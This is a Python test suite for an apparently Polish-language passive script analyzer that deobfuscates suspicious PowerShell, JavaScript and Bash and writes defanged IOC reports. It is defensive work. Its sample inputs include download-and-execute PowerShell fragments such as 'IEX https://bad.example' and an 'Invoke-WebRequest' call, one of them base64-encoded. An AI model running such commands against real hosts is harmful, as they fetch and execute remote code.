from __future__ import annotations

import hashlib
import io
import json
import os
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from dataclasses import replace
from pathlib import Path
from unittest.mock import patch

from main import build_parser, config_from_args, main
from config import AnalysisConfig
from errors import ConfigurationError, InputFileError, ReportError
from models import (
    AnalysisResult,
    ConnectionCheck,
    Finding,
    Hashes,
    IOC,
    ObfuscationSignal,
    SourceMetadata,
    TimestampInfo,
    Transformation,
)
from pipeline import analyze_and_write, analyze_file, merge_findings
from reporting import (
    analysis_directory,
    atomic_write,
    build_pdf,
    pdf_lines,
    pdf_text,
    pdf_wrap,
    render_json,
    render_pdf,
    render_terminal,
    report_payload,
    safe_component,
    terminal_text,
    write_reports,
)


def sample_result() -> AnalysisResult:
    return AnalysisResult(
        schema_version="1.2",
        source=SourceMetadata("C:/tmp/<bad>.ps1", "<bad>.ps1", 10, "2026-01-01T00:00:00Z"),
        language="powershell",
        hashes=Hashes("a" * 64, "b" * 40, "c" * 32),
        started_at=TimestampInfo("2026-01-01T00:00:00Z", "system"),
        completed_at=TimestampInfo("2026-01-01T00:00:01Z", "system"),
        findings=(
            Finding("PS-1", "Podejrzane <x>", "high", "opis", 1, "IEX <script>", ("tag",)),
        ),
        obfuscation_signals=(ObfuscationSignal("base64", "high", 1, "encoded"),),
        transformations=(Transformation("base64", 1, "AAA", "IEX"),),
        iocs=(IOC("domain", "bad.example", ("original",)),),
        connection_checks=(
            ConnectionCheck("domain", "bad.example", "confirmed", 1, 1),
        ),
        connection_matches=(),
        reputation=(),
        warnings=("uwaga",),
        deobfuscated_text="IEX https://bad.example",
    )


class ReportingTests(unittest.TestCase):
    def test_safe_component_transliterates_and_bounds_names(self) -> None:
        self.assertEqual(safe_component("  żółć / test  "), "zoc-test")
        self.assertEqual(safe_component("..."), "analysis")
        self.assertLessEqual(len(safe_component("x" * 200)), 80)

    def test_report_payload_and_json_include_summary(self) -> None:
        result = sample_result()
        payload = report_payload(result)
        self.assertEqual(payload["summary"]["finding_count"], 1)
        self.assertEqual(payload["summary"]["connection_confirmed_count"], 1)
        self.assertEqual(payload["iocs"][0]["value"], "bad[.]example")
        self.assertEqual(payload["connection_checks"][0]["ioc_value"], "bad[.]example")
        self.assertEqual(payload["deobfuscated_text"], "IEX hxxps://bad[.]example")
        rendered = json.loads(render_json(result))
        self.assertEqual(rendered["hashes"]["sha256"], "a" * 64)

    def test_terminal_text_removes_control_sequences(self) -> None:
        self.assertEqual(terminal_text("ok\x1b[31m\nnext", limit=20), "ok [31m next")
        self.assertEqual(terminal_text("abcdef", limit=3), "abc")

    def test_render_terminal_presents_results_without_progress_section(self) -> None:
        rendered = render_terminal(sample_result())
        self.assertNotIn("ETAPY ANALIZY", rendered)
        self.assertIn("DETEKCJE (1)", rendered)
        self.assertIn("TRANSFORMACJE (1)", rendered)
        self.assertIn("SPRAWDZENIE POLACZEN (1)", rendered)
        self.assertIn("TAK - zarejestrowano zdarzenie polaczenia", rendered)
        self.assertIn("CZY SKRYPT BYL URUCHAMIANY", rendered)
        self.assertIn("IEX <script>", rendered)
        self.assertIn("bad[.]example", rendered)
        self.assertIn("Analizator nie uruchamial badanego kodu", rendered)

    def test_pdf_helpers_escape_wrap_and_build_document(self) -> None:
        self.assertEqual(pdf_text("a(b)\\ż"), "a\\(b\\)\\\\z")
        self.assertEqual(pdf_text("bad．example\x00ł"), "bad[.]example l")
        lines = pdf_lines(sample_result())
        self.assertIn("RAPORT PASYWNEJ ANALIZY SKRYPTU", lines)
        document = build_pdf([f"line {index}" for index in range(70)])
        self.assertTrue(document.startswith(b"%PDF-1.4"))
        self.assertIn(b"/Count 2", document)
        self.assertIn(b"Strona 2 / 2", document)
        self.assertIn(b"/Count 1", build_pdf([]))
        rendered = render_pdf(sample_result())
        self.assertIn(b"PODSUMOWANIE", rendered)
        self.assertIn(b"(Wysokie lub krytyczne)", rendered)
        self.assertIn(b"(HIGH)", rendered)
        self.assertIn(b"bad[.]example", rendered)
        self.assertNotIn(b"bad.example", rendered)
        self.assertTrue(rendered.endswith(b"%%EOF\n"))

    def test_pdf_wrap_measures_glyphs_and_breaks_long_values(self) -> None:
        self.assertEqual(pdf_wrap("WW ii", 20, 10), ["WW", "ii"])
        self.assertEqual(pdf_wrap("iiii", 20, 10), ["iiii"])
        self.assertEqual(pdf_wrap("abcd", 20, 10, monospace=True), ["abc", "d"])
        self.assertEqual(pdf_wrap("", 20, 10), [""])

    def test_pdf_repeats_section_caption_across_pages(self) -> None:
        document = build_pdf(["IOC (80)"] + ["ip: 192[.]0[.]2[.]10"] * 80)
        self.assertIn(b"IOC \\(80\\) / ciag dalszy", document)
        self.assertIn(b"/Count 3", document)

    def test_pdf_ioc_section_shows_defanged_values_without_source_labels(self) -> None:
        result = replace(sample_result(), iocs=(
            IOC("domain", "bad.example", ("original",)),
            IOC("ip", "192.0.2.10", ("deobfuscated",)),
            IOC("url", "https://bad.example/a", ("deobfuscated", "original")),
        ))
        lines = pdf_lines(result)
        start = lines.index("IOC (3)")
        self.assertEqual(lines[start + 1 : start + 4], [
            "domain: bad[.]example",
            "ip: 192[.]0[.]2[.]10",
            "url: hxxps://bad[.]example/a",
        ])
        empty_lines = pdf_lines(replace(result, iocs=()))
        self.assertEqual(empty_lines[empty_lines.index("IOC (0)") + 1], "  Brak")

    def test_atomic_write_analysis_directory_and_reports(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            path = atomic_write(root / "nested" / "file.bin", b"value")
            self.assertEqual(path.read_bytes(), b"value")
            result = sample_result()
            analysis_dir = analysis_directory(result, root)
            self.assertEqual(
                analysis_dir.name,
                "bad-powershell__2026-01-01_00-00-01_UTC__sha256-aaaaaaaa",
            )
            outputs = write_reports(result, root, ("json", "pdf"))
            self.assertEqual(
                {path.name for path in outputs},
                {"raport.json", "raport.pdf", "deobfuscated.txt"},
            )
            self.assertEqual({path.suffix for path in outputs}, {".json", ".pdf", ".txt"})
            self.assertTrue(all(path.is_file() for path in outputs))
            deobfuscated = next(path for path in outputs if path.suffix == ".txt")
            self.assertEqual(
                deobfuscated.read_text(encoding="utf-8"),
                "IEX hxxps://bad[.]example",
            )
            with self.assertRaises(ReportError):
                write_reports(result, root, ("xml",))
            with self.assertRaisesRegex(ReportError, "Kopia dowodowa"):
                write_reports(result, root, ("json",), b"wrong")


class PipelineTests(unittest.TestCase):
    def test_cleanup_writes_readable_copy_and_preserves_original_evidence(self) -> None:
        source = (
            b"const label = 'Scr' + 'ipt';  \n"
            b"if (false || 1 === 2) { 42; }\n"
            b"for (let index = 0; index < 0; index++) { 99; }\n"
        )
        with (
            tempfile.TemporaryDirectory() as directory,
            patch("pipeline.scan_engines", return_value=((), ())),
        ):
            root = Path(directory)
            script = root / "example.js"
            script.write_bytes(source)
            settings = AnalysisConfig(output_dir=root / "reports", report_formats=("json",))
            result, outputs = analyze_and_write(script, settings)
            artifacts = {path.name: path for path in outputs}
            self.assertEqual(script.read_bytes(), source)
            self.assertEqual(artifacts["evidence.bin"].read_bytes(), source)
            self.assertEqual(
                artifacts["deobfuscated.txt"].read_text(encoding="utf-8"),
                "const label = 'Script';\n"
                "; /* ScriptScanner: usunięto martwy blok (linia 2 w oryginale) */\n"
                "; /* ScriptScanner: usunięto pętlę o zerowej liczbie iteracji "
                "(linia 3 w oryginale) */\n",
            )
            self.assertEqual(
                {(change.kind, change.line) for change in result.transformations},
                {("formatting", 1), ("string-concatenation", 1), ("dead-code", 2), ("dead-code", 3)},
            )
            self.assertTrue(all(path.is_relative_to(settings.output_dir) for path in outputs))

            unchanged = root / "active.js"
            unchanged.write_text("if (true || 1 === 2) { 42; }\n", encoding="utf-8")
            result = analyze_file(unchanged, settings)
            self.assertEqual(result.transformations, ())
            self.assertIsNone(result.deobfuscated_text)

            with patch("pipeline.MAX_CLEANUP_EDITS", 1), patch("script_cleanup.MAX_CLEANUP_EDITS", 1):
                result = analyze_file(script, settings)
            self.assertTrue(any("limit 1 zmian" in warning for warning in result.warnings))

    def test_copy_annotations_follow_decoded_line_breaks_and_stay_out_of_detections(self) -> None:
        source = b"const label = 'first\\x0asecond';\nwhile (false) { 42; }\nconst keep = 7;\n"
        with (
            tempfile.TemporaryDirectory() as directory,
            patch("pipeline.scan_engines", return_value=((), ())) as scan,
        ):
            root = Path(directory)
            script = root / "example.js"
            script.write_bytes(source)
            rules_file = root / "rules.json"
            rules_file.write_text(json.dumps([{
                "id": "CUSTOM-ANNOTATION", "title": "Adnotacja", "description": "Adnotacja kopii",
                "severity": "medium", "languages": ["javascript"], "literal": "ScriptScanner",
            }]), encoding="utf-8")
            settings = AnalysisConfig(rules_file=rules_file, output_dir=root / "reports")
            result = analyze_file(script, settings)
            self.assertEqual(
                result.deobfuscated_text,
                "const label = 'first\nsecond';\n"
                "; /* ScriptScanner: usunięto pętlę o zerowej liczbie iteracji "
                "(linia 2 w oryginale) */\n"
                "const keep = 7;\n",
            )
            self.assertFalse(any(item.rule_id == "CUSTOM-ANNOTATION" for item in result.findings))
            self.assertNotIn("ScriptScanner", scan.call_args.args[0])

    def test_custom_rules_use_literals_and_scan_both_representations(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            script = root / "sample.js"
            rules_file = root / "rules.json"
            script.write_text("const x = 'Mar' + 'ker.*';\nconst y = 'MarkerX';\n", encoding="utf-8")
            rule = {
                "id": "CUSTOM-MARKER", "title": "Marker", "description": "Marker projektu",
                "severity": "medium", "languages": ["javascript"], "literal": "marker.*",
            }
            rules_file.write_text(json.dumps([rule]), encoding="utf-8")
            settings = AnalysisConfig(rules_file=rules_file, output_dir=root / "out")
            findings = [item for item in analyze_file(script, settings).findings
                        if item.rule_id == rule["id"]]
            self.assertEqual([(item.line, item.tags) for item in findings], [
                (1, ("custom", "deobfuscated")),
            ])
            for invalid in ([rule, rule], [{**rule, "languages": [[]]}], [{**rule, "id": ""}]):
                rules_file.write_text(json.dumps(invalid), encoding="utf-8")
                with self.assertRaises(ConfigurationError):
                    analyze_file(script, settings)
            rules_file.write_bytes(b" " * 65_537)
            with self.assertRaisesRegex(ConfigurationError, "64 KiB"):
                analyze_file(script, settings)

    def test_merge_findings_marks_only_new_transformed_detections(self) -> None:
        original = (Finding("A", "a", "low", "d", 1, "same", ()),)
        transformed = (
            Finding("A", "a", "low", "d", 1, "same", ()),
            Finding("B", "b", "high", "d", 2, "new", ()),
        )
        merged = merge_findings(original, transformed)
        self.assertEqual(len(merged), 2)
        self.assertIn("deobfuscated", merged[1].tags)

    def test_analyze_file_covers_hashes_rules_deobfuscation_iocs_and_logs(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            script = root / "sample.ps1"
            encoded = "SUVYIGh0dHBzOi8vYmFkLmV4YW1wbGUvYQ=="
            original = f"$x='{encoded}'\nInvoke-WebRequest https://bad.example/a\n"
            script.write_text(original, encoding="utf-8")
            log = root / "connections.log"
            log.write_text("2026-01-01T00:00:00Z https://bad.example/a\n", encoding="utf-8")
            config = AnalysisConfig(connection_logs=(log,), report_formats=("json",))
            progress: list[tuple[int, int, str]] = []
            result = analyze_file(
                script,
                config,
                progress=lambda step, total, message: progress.append((step, total, message)),
            )
            self.assertEqual(script.read_text(encoding="utf-8"), original)
            self.assertTrue(result.findings)
            self.assertTrue(result.transformations)
            self.assertTrue(result.iocs)
            self.assertTrue(result.connection_matches)
            self.assertEqual(result.connection_checks[0].status, "mentioned-only")
            self.assertIsNotNone(result.deobfuscated_text)
            self.assertEqual([item[0] for item in progress], [1, 2, 3, 4, 5, 6])
            self.assertTrue(all(item[1] == 6 and item[2] for item in progress))

    def test_analyze_file_records_bad_log_as_warning(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            script = Path(directory) / "sample.sh"
            script.write_text("echo ok", encoding="utf-8")
            config = AnalysisConfig(connection_logs=(Path(directory) / "missing.log",))
            result = analyze_file(script, config)
            self.assertIn("Nie mozna odczytac logu", result.warnings[0])
            self.assertTrue(all(item.status == "not-checked" for item in result.connection_checks))

    def test_analyze_and_write_creates_requested_reports(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            script = root / "sample.js"
            script.write_text("const host='bad.example';", encoding="utf-8")
            config = AnalysisConfig(output_dir=root / "out", report_formats=("json",))
            progress: list[int] = []
            result, outputs = analyze_and_write(
                script,
                config,
                progress=lambda step, _total, _message: progress.append(step),
            )
            self.assertEqual(result.language, "javascript")
            self.assertEqual([path.name for path in outputs], [
                "raport.json", "evidence.bin", "SHA256SUMS",
            ])
            self.assertEqual(outputs[1].read_bytes(), script.read_bytes())
            checksums = outputs[-1].read_text(encoding="ascii").splitlines()
            self.assertEqual(checksums, [
                f"{hashlib.sha256(path.read_bytes()).hexdigest()}  {path.name}"
                for path in outputs[:-1]
            ])
            retry = write_reports(result, config.output_dir, config.report_formats, script.read_bytes())
            self.assertNotEqual(outputs[0].parent, retry[0].parent)
            self.assertEqual(progress, [1, 2, 3, 4, 5, 6])

    def test_committed_language_examples_distinguish_blocked_allowed_and_host_evidence(self) -> None:
        repository = Path(__file__).resolve().parents[1]
        examples = (
            (
                "suspicious_obfuscated.ps1",
                "connection_history.log",
                "powershell",
                {"https://bad.example/a", "192.0.2.10"},
            ),
            (
                "suspicious_obfuscated.js",
                "connection_history_javascript.log",
                "javascript",
                {"https://bad-js.example/a", "198.51.100.20"},
            ),
            (
                "suspicious_obfuscated.sh",
                "connection_history_bash.log",
                "bash",
                {"https://bad-bash.example/a", "203.0.113.25"},
            ),
        )
        for script_name, log_name, language, expected_matches in examples:
            with self.subTest(language=language):
                script = repository / "examples" / script_name
                log = repository / "examples" / log_name
                original = script.read_bytes()
                result = analyze_file(script, AnalysisConfig(connection_logs=(log,)))
                self.assertEqual(script.read_bytes(), original)
                self.assertEqual(result.language, language)
                self.assertGreaterEqual(len(result.findings), 2)
                self.assertEqual(
                    {item.kind for item in result.obfuscation_signals},
                    {"base64", "hex-escapes", "string-concatenation"},
                )
                self.assertEqual(len(result.connection_matches), 3)
                statuses = {item.ioc_value: item.status for item in result.connection_checks}
                self.assertNotIn("confirmed", statuses.values())
                self.assertIn("blocked", statuses.values())
                self.assertIn("host-only", statuses.values())
                self.assertTrue(expected_matches <= set(statuses))
                self.assertEqual(result.execution_check.status, "not-checked")


class CliTests(unittest.TestCase):
    def test_build_parser_and_config_from_args(self) -> None:
        parser = build_parser()
        self.assertIn("usage: scriptscanner ", parser.format_usage())
        args = parser.parse_args(
            [
                "sample.ps1",
                "--mode",
                "raport",
                "--type",
                "json",
                "--enable-network",
                "--reputation",
                "virustotal",
                "--rules",
                "rules.json",
            ]
        )
        with patch.dict(os.environ, {"INFA_SLED_API_KEY": "secret"}):
            config = config_from_args(args)
        self.assertEqual(config.report_formats, ("json",))
        self.assertEqual(config.reputation_api_key, "secret")
        self.assertEqual(config.rules_file, Path("rules.json"))
        defaults = parser.parse_args(["sample.ps1"])
        self.assertEqual(defaults.output, Path("raport"))
        self.assertEqual(defaults.mode, "terminal")
        self.assertIsNone(defaults.report_type)
        report_defaults = parser.parse_args(["sample.ps1", "--mode", "raport"])
        self.assertEqual(config_from_args(report_defaults).report_formats, ("json", "pdf"))
        for report_type, expected in (
            ("json", ("json",)),
            ("pdf", ("pdf",)),
            ("all", ("json", "pdf")),
        ):
            with self.subTest(report_type=report_type):
                selected = parser.parse_args(
                    ["sample.ps1", "--mode", "raport", "--type", report_type]
                )
                self.assertEqual(config_from_args(selected).report_formats, expected)
        with self.assertRaises(ConfigurationError):
            config_from_args(parser.parse_args(["sample.ps1", "--type", "pdf"]))

    def test_main_reports_success_and_controlled_error(self) -> None:
        result = sample_result()
        with patch("main.analyze_file", return_value=result) as analyzer:
            with patch("main.analyze_and_write") as writer:
                stdout = io.StringIO()
                with redirect_stdout(stdout):
                    code = main(["sample.ps1"])
                analyzer.assert_called_once()
                writer.assert_not_called()
        self.assertEqual(code, 0)
        self.assertIn("Analiza pliku", stdout.getvalue())
        self.assertIn("SPRAWDZENIE POLACZEN", stdout.getvalue())
        self.assertNotIn("Zapisane pliki", stdout.getvalue())

        with patch("main.analyze_and_write", return_value=(result, (Path("raport.json"),))):
            stdout = io.StringIO()
            with redirect_stdout(stdout):
                code = main(["sample.ps1", "--mode", "raport", "--type", "json"])
        self.assertEqual(code, 0)
        self.assertIn("Analiza zakonczona", stdout.getvalue())
        self.assertIn("Zapisane pliki", stdout.getvalue())

        with patch("main.analyze_file", side_effect=InputFileError("missing")):
            stderr = io.StringIO()
            with redirect_stderr(stderr):
                code = main(["missing.ps1"])
        self.assertEqual(code, 2)
        self.assertIn("missing", stderr.getvalue())


if __name__ == "__main__":
    unittest.main()
